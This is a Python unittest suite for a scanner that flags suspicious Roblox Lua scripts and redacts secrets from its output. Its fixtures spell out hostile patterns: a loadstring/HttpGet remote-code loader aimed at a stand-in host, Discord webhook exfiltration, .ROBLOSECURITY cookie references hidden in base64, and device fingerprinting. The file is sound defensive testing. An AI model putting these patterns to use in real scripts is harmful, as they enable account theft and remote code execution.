import base64
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
SCANNER = ROOT / "tools" / "scan_lua.py"


class ScannerTests(unittest.TestCase):
    def run_scanner(self, source: str):
        with tempfile.TemporaryDirectory() as temp_dir:
            script = Path(temp_dir) / "sample.lua"
            script.write_text(source, encoding="utf-8")
            return subprocess.run(
                [sys.executable, str(SCANNER), str(script)],
                text=True,
                capture_output=True,
                check=False,
            )

    def test_detects_remote_loader_webhook_and_filesystem_access(self):
        result = self.run_scanner(
            'loadstring(game:HttpGet("https://example.invalid/x.lua"))()\n'
            'local hook = "https://discord.com/api/webhooks/123/abc"\n'
            'writefile("x.txt", "data")\n'
        )
        self.assertEqual(result.returncode, 1)
        self.assertIn("REMOTE_CODE_EXECUTION", result.stdout)
        self.assertIn("REMOTE_FETCH", result.stdout)
        self.assertIn("WEBHOOK", result.stdout)
        self.assertIn("LOCAL_FILE_ACCESS", result.stdout)

    def test_detects_executor_introspection_and_session_metadata(self):
        result = self.run_scanner(
            "local id = game.Players.LocalPlayer.UserId\n"
            "local env = getgenv()\n"
            "local mt = getrawmetatable(game)\n"
            "request({Url='https://example.invalid', Method='POST'})\n"
        )
        self.assertEqual(result.returncode, 1)
        self.assertIn("IDENTITY_OR_SESSION", result.stdout)
        self.assertIn("EXECUTOR_INTROSPECTION", result.stdout)
        self.assertIn("EXECUTOR_NETWORK", result.stdout)

    def test_decodes_base64_string_and_flags_credentials(self):
        packed = base64.b64encode(b'local key = ".ROBLOSECURITY"').decode("ascii")
        result = self.run_scanner(f'local payload = "{packed}"\n')
        self.assertEqual(result.returncode, 1)
        self.assertIn("CREDENTIALS", result.stdout)
        self.assertIn("base64-decoded", result.stdout)

    def test_detects_device_fingerprint_collection(self):
        result = self.run_scanner(
            "local hwid = gethwid()\n"
            "local client = getclientid()\n"
        )
        self.assertEqual(result.returncode, 1)
        self.assertIn("IDENTITY_OR_SESSION", result.stdout)

    def test_clean_lua_has_no_configured_indicators(self):
        result = self.run_scanner(
            "local total = 2 + 3\n"
            "print(total)\n"
        )
        self.assertEqual(result.returncode, 0)
        self.assertIn("No configured indicator found", result.stdout)

    def test_redacts_plaintext_credentials_and_webhook_values(self):
        session_canary = "CANARY_SESSION_SECRET_7f2a"
        webhook_canary = "CANARY_WEBHOOK_SECRET_91bd"
        result = self.run_scanner(
            f'local cookie = ".ROBLOSECURITY={session_canary}"\n'
            f'local hook = "https://discord.com/api/webhooks/123/{webhook_canary}"\n'
        )
        self.assertEqual(result.returncode, 1)
        combined = result.stdout + result.stderr
        self.assertIn("CREDENTIALS", combined)
        self.assertIn("WEBHOOK", combined)
        self.assertNotIn(session_canary, combined)
        self.assertNotIn(webhook_canary, combined)
        self.assertNotIn(".ROBLOSECURITY=", combined)
        self.assertNotIn("/api/webhooks/123/", combined)

    def test_redacts_secrets_found_after_base64_decoding(self):
        canary = "CANARY_DECODED_SECRET_4c81"
        decoded = f'local access_token = "{canary}"'
        packed = base64.b64encode(decoded.encode("utf-8")).decode("ascii")
        result = self.run_scanner(f'local payload = "{packed}"\n')
        self.assertEqual(result.returncode, 1)
        self.assertIn("CREDENTIALS", result.stdout)
        self.assertIn("base64-decoded", result.stdout)
        self.assertNotIn(canary, result.stdout + result.stderr)

    def test_scanner_never_executes_script(self):
        result = self.run_scanner(
            'error("this file must be read as text, not executed")\n'
            'print("REMOTE_CODE_EXECUTION marker: loadstring(")\n'
        )
        self.assertEqual(result.returncode, 1)
        self.assertIn("REMOTE_CODE_EXECUTION", result.stdout)
        self.assertNotIn("this file must be read as text", result.stderr)


if __name__ == "__main__":
    unittest.main()
